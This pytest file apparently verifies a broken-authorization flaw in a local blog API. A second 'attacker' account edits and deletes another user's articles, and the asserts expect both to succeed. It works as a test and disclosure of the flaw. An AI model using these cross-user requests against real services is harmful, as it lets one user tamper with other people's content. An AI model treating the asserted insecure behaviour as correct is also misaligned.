import pytest
import requests

BASE_URL = "http://127.0.0.1:3000/api"
TIMEOUT = 20

def create_user(username, email, password):
    url = f"{BASE_URL}/users"
    payload = {"user": {"username": username, "email": email, "password": password}}
    resp = requests.post(url, json=payload, timeout=TIMEOUT)
    resp.raise_for_status()
    data = resp.json()
    token = data["user"]["token"]
    return token

def create_article(token, title, description="desc", body="body"):
    url = f"{BASE_URL}/articles"
    headers = {"Authorization": f"Token {token}"}
    payload = {"article": {"title": title, "description": description, "body": body}}
    resp = requests.post(url, json=payload, headers=headers, timeout=TIMEOUT)
    resp.raise_for_status()
    data = resp.json()
    slug = data["article"]["slug"]
    return slug

def get_article(slug):
    url = f"{BASE_URL}/articles/{slug}"
    resp = requests.get(url, timeout=TIMEOUT)
    return resp

def update_article(token, slug, title):
    url = f"{BASE_URL}/articles/{slug}"
    headers = {"Authorization": f"Token {token}"}
    payload = {"article": {"title": title}}
    resp = requests.put(url, json=payload, headers=headers, timeout=TIMEOUT)
    return resp

def delete_article(token, slug):
    url = f"{BASE_URL}/articles/{slug}"
    headers = {"Authorization": f"Token {token}"}
    resp = requests.delete(url, headers=headers, timeout=TIMEOUT)
    return resp

@pytest.mark.timeout(120)
def test_article_update_delete_vulnerability():
    # Create two users
    owner_token = create_user("owner1", "owner1@test.com", "pass123")
    attacker_token = create_user("attacker1", "attacker1@test.com", "pass123")

    # Owner creates an article
    original_slug = create_article(owner_token, "Original Owner Article")
    # Verify article exists
    resp = get_article(original_slug)
    assert resp.status_code == 200, f"GET article failed with status {resp.status_code}"
    article_data = resp.json()
    assert article_data["article"]["title"] == "Original Owner Article", "Article title mismatch after creation"

    # Attacker updates the article
    update_resp = update_article(attacker_token, original_slug, "Hacked By User2")
    assert update_resp.status_code == 200, f"PUT article failed with status {update_resp.status_code}"
    updated_article = update_resp.json()
    assert updated_article["article"]["title"] == "Hacked By User2", "Article title not updated by attacker"

    # Verify the title changed via GET
    resp = get_article(original_slug)
    assert resp.status_code == 200, f"GET article after update failed with status {resp.status_code}"
    article_data = resp.json()
    assert article_data["article"]["title"] == "Hacked By User2", "Article title not updated in GET response"

    # Owner creates a second article to delete
    delete_slug = create_article(owner_token, "Article To Delete")

    # Attacker deletes the article
    del_resp = delete_article(attacker_token, delete_slug)
    assert del_resp.status_code == 200, f"DELETE article failed with status {del_resp.status_code}"

    # GET the deleted article and verify it returns 200 with empty object {}
    resp = get_article(delete_slug)
    assert resp.status_code == 200, f"GET deleted article failed with status {resp.status_code}"
    # The API is documented to return an empty object for deleted articles
    # Some implementations may return an empty body; handle both cases
    if resp.text.strip() == "":
        body = {}
    else:
        body = resp.json()
    assert body == {}, f"Expected empty object for deleted article, got {body}"
    # End of test
    # Note: This test assumes that the API returns an empty JSON object {} for a deleted article.
    # If the implementation returns a different structure (e.g., {"article": null}), the assertion
    # would need to be adjusted accordingly.
